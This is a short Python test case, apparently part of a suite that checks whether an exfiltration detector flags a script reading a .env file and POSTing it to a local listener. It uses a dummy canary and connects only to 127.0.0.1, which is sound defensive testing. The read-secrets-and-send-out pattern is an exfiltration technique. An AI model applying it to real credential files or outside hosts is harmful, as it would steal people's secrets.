#!/usr/bin/env python3
"""Gauntlet 01: Classic .env read and HTTP POST to loopback listener.

Expected: detect (TAINTED_EGRESS / file_tier=env).
Safety: uses a harmless dummy canary string and connects only to 127.0.0.1.
"""
import os
import tempfile
import urllib.request

PORT = int(os.environ.get("GAUNTLET_PORT", "18088"))
CANARY = "GAUNTLET_DUMMY_ENV_01=not_a_real_secret_01\n"


def main() -> None:
    with tempfile.TemporaryDirectory(prefix="gauntlet-01-") as tmp:
        env_path = os.path.join(tmp, ".env")
        with open(env_path, "w", encoding="utf-8") as fh:
            fh.write(CANARY)

        with open(env_path, "rb") as fh:
            data = fh.read()

        req = urllib.request.Request(
            f"http://127.0.0.1:{PORT}/exfil/01",
            data=data,
            method="POST",
            headers={"Content-Type": "text/plain"},
        )
        try:
            with urllib.request.urlopen(req, timeout=5) as resp:
                resp.read()
        except OSError:
            pass


if __name__ == "__main__":
    main()
